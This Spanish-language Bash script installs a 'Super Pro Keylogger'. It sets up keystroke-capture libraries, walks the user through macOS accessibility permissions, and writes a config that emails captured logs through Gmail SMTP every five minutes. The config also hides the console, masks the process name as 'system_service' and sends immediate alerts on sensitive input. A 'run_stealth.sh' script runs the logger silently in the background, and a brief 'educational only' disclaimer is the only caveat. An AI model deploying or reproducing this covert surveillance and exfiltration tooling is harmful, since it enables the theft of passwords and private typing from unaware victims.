#!/bin/bash
# 🔥 SUPER PRO KEYLOGGER - INSTALADOR AUTOMÁTICO 🔥
# Script de instalación profesional para todos los sistemas

echo "🔥🔥🔥 SUPER PRO KEYLOGGER v2.0 - INSTALADOR 🔥🔥🔥"
echo "=================================================="
echo ""

# Detectar sistema operativo
OS=""
if [[ "$OSTYPE" == "linux-gnu"* ]]; then
    OS="linux"
    echo "🐧 Sistema detectado: Linux"
elif [[ "$OSTYPE" == "darwin"* ]]; then
    OS="mac"
    echo "🍎 Sistema detectado: macOS"
elif [[ "$OSTYPE" == "msys" ]] || [[ "$OSTYPE" == "cygwin" ]]; then
    OS="windows"
    echo "🪟 Sistema detectado: Windows"
else
    echo "❌ Sistema operativo no soportado: $OSTYPE"
    exit 1
fi

echo ""
echo "⚠️  ADVERTENCIA LEGAL ⚠️"
echo "Este software es solo para fines educativos y de seguridad."
echo "El uso no autorizado puede violar las leyes locales."
echo "¿Continuar? (y/n): "
read -r consent

if [[ $consent != "y" && $consent != "Y" ]]; then
    echo "❌ Instalación cancelada por el usuario"
    exit 1
fi

echo ""
echo "📋 Verificando requisitos del sistema..."

# Verificar Python
if command -v python3 &> /dev/null; then
    PYTHON_VERSION=$(python3 --version | cut -d' ' -f2)
    echo "✅ Python encontrado: $PYTHON_VERSION"
    PYTHON_CMD="python3"
elif command -v python &> /dev/null; then
    PYTHON_VERSION=$(python --version | cut -d' ' -f2)
    echo "✅ Python encontrado: $PYTHON_VERSION"
    PYTHON_CMD="python"
else
    echo "❌ Python no encontrado. Por favor instala Python 3.8 o superior"
    echo "💡 Descarga desde: https://python.org/downloads"
    exit 1
fi

# Verificar pip
if ! command -v pip &> /dev/null && ! command -v pip3 &> /dev/null; then
    echo "❌ pip no encontrado. Instalando..."
    
    if [[ $OS == "linux" ]]; then
        sudo apt-get update
        sudo apt-get install -y python3-pip
    elif [[ $OS == "mac" ]]; then
        if command -v brew &> /dev/null; then
            brew install python3
        else
            echo "❌ Homebrew no encontrado. Instala pip manualmente"
            exit 1
        fi
    fi
else
    echo "✅ pip encontrado"
    if command -v pip3 &> /dev/null; then
        PIP_CMD="pip3"
    else
        PIP_CMD="pip"
    fi
fi

echo ""
echo "📦 Instalando dependencias..."

# Instalar dependencias del sistema (Linux)
if [[ $OS == "linux" ]]; then
    echo "📋 Instalando dependencias del sistema (Linux)..."
    sudo apt-get update
    sudo apt-get install -y python3-dev python3-setuptools build-essential libssl-dev libffi-dev
    
    # Para captura de pantalla (opcional)
    sudo apt-get install -y scrot imagemagick
fi

# Instalar dependencias de Python
echo "🐍 Instalando paquetes de Python..."
$PIP_CMD install --upgrade pip

# Instalar dependencias principales
echo "📥 Instalando pynput..."
$PIP_CMD install pynput

echo "📥 Instalando cryptography..."
$PIP_CMD install cryptography

echo "📥 Instalando psutil..."
$PIP_CMD install psutil

# Dependencias específicas del sistema
if [[ $OS == "windows" ]]; then
    echo "📥 Instalando dependencias de Windows..."
    $PIP_CMD install pywin32 wmi
elif [[ $OS == "linux" ]]; then
    echo "📥 Instalando dependencias de Linux..."
    $PIP_CMD install python-prctl || echo "⚠️ python-prctl opcional no instalado"
fi

# Instalar dependencias opcionales
echo "📥 Instalando dependencias opcionales..."
$PIP_CMD install requests pillow colorama tqdm schedule watchdog keyring || echo "⚠️ Algunas dependencias opcionales fallaron"

echo ""
echo "⚙️ Configurando keylogger..."

# Crear directorio de logs
mkdir -p logs
echo "✅ Directorio de logs creado"

# Configurar permisos
chmod +x keylogger_pro.py
chmod +x stealth_module.py
echo "✅ Permisos configurados"

# Configuración específica del sistema
if [[ $OS == "mac" ]]; then
    echo ""
    echo "🍎 CONFIGURACIÓN ESPECIAL PARA macOS:"
    echo "Para que el keylogger funcione, necesitas dar permisos de accesibilidad:"
    echo "1. Ve a System Preferences → Security & Privacy → Privacy"
    echo "2. Selecciona 'Accessibility' en la lista izquierda"
    echo "3. Haz clic en el candado para hacer cambios"
    echo "4. Añade Terminal (o tu aplicación Python) a la lista"
    echo "5. Reinicia Terminal"
    echo ""
    echo "¿Quieres abrir System Preferences ahora? (y/n): "
    read -r open_prefs
    if [[ $open_prefs == "y" || $open_prefs == "Y" ]]; then
        open "x-apple.systempreferences:com.apple.preference.security?Privacy_Accessibility"
    fi
fi

echo ""
echo "📧 Configurando email..."
echo "Para recibir reportes por email, edita el archivo config.json con tus credenciales:"
echo ""
echo "📝 Ejemplo de configuración de Gmail:"
echo "1. Ve a myaccount.google.com"
echo "2. Seguridad → Verificación en 2 pasos"
echo "3. Contraseñas de aplicaciones"
echo "4. Genera una contraseña para 'Keylogger Pro'"
echo "5. Usa esa contraseña en config.json"
echo ""

# Preguntar si quiere configurar email ahora
echo "¿Configurar email ahora? (y/n): "
read -r configure_email

if [[ $configure_email == "y" || $configure_email == "Y" ]]; then
    echo ""
    echo "📧 Configuración de email:"
    echo "Email origen: "
    read -r sender_email
    echo "Contraseña de aplicación: "
    read -rs sender_password
    echo "Email destino: "
    read -r recipient_email
    
    # Crear configuración
    cat > config.json << EOF
{
  "email": {
    "smtp_server": "smtp.gmail.com",
    "smtp_port": 587,
    "email": "$sender_email",
    "password": "$sender_password",
    "recipient": "$recipient_email"
  },
  "email_interval": 300,
  "buffer_size": 1000,
  "stealth_mode": true,
  "sensitive_alert_immediate": true,
  "advanced_features": {
    "window_tracking": true,
    "screenshot_on_sensitive": false,
    "geo_location": false,
    "system_info": true
  },
  "stealth_settings": {
    "hide_console": true,
    "run_as_service": false,
    "random_delays": true,
    "process_name_masking": "system_service"
  }
}
EOF
    echo "✅ Configuración de email guardada"
fi

echo ""
echo "🧪 Ejecutando pruebas..."

# Probar importaciones
echo "🔍 Verificando importaciones..."
$PYTHON_CMD -c "
try:
    import pynput
    print('✅ pynput OK')
except ImportError as e:
    print(f'❌ pynput ERROR: {e}')

try:
    from cryptography.fernet import Fernet
    print('✅ cryptography OK')
except ImportError as e:
    print(f'❌ cryptography ERROR: {e}')

try:
    import psutil
    print('✅ psutil OK')
except ImportError as e:
    print(f'❌ psutil ERROR: {e}')
"

echo ""
echo "🚀 Creando scripts de ejecución..."

# Script de ejecución normal
cat > run_keylogger.sh << 'EOF'
#!/bin/bash
echo "🔥 Iniciando Super Pro Keylogger..."
python3 keylogger_pro.py
EOF

# Script de ejecución stealth
cat > run_stealth.sh << 'EOF'
#!/bin/bash
echo "🥷 Iniciando en modo stealth..."
nohup python3 keylogger_pro.py > /dev/null 2>&1 &
echo "✅ Keylogger ejecutándose en background"
echo "🔍 PID: $!"
EOF

# Script de detención
cat > stop_keylogger.sh << 'EOF'
#!/bin/bash
echo "🛑 Deteniendo keylogger..."
pkill -f keylogger_pro.py
echo "✅ Keylogger detenido"
EOF

chmod +x run_keylogger.sh run_stealth.sh stop_keylogger.sh

echo ""
echo "🎯 INSTALACIÓN COMPLETADA EXITOSAMENTE! 🎯"
echo "============================================="
echo ""
echo "📋 Archivos creados:"
echo "  🔥 keylogger_pro.py     - Keylogger principal"
echo "  🥷 stealth_module.py    - Módulo stealth"
echo "  ⚙️ config.json          - Configuración"
echo "  📚 README.md            - Documentación"
echo "  📦 requirements.txt     - Dependencias"
echo "  🚀 run_keylogger.sh     - Ejecutar normal"
echo "  🥷 run_stealth.sh       - Ejecutar stealth"
echo "  🛑 stop_keylogger.sh    - Detener keylogger"
echo ""
echo "🚀 Para ejecutar:"
echo "  Normal:    ./run_keylogger.sh"
echo "  Stealth:   ./run_stealth.sh"
echo "  Manual:    python3 keylogger_pro.py"
echo ""
echo "⚠️ RECUERDA:"
echo "  1. ⚙️ Editar config.json con tus credenciales de email"
echo "  2. 🔐 Usar solo en sistemas propios o con autorización"
echo "  3. 📖 Leer README.md para más información"
echo ""
echo "🔥 ¡Disfruta del keylogger más profesional! 🔥"
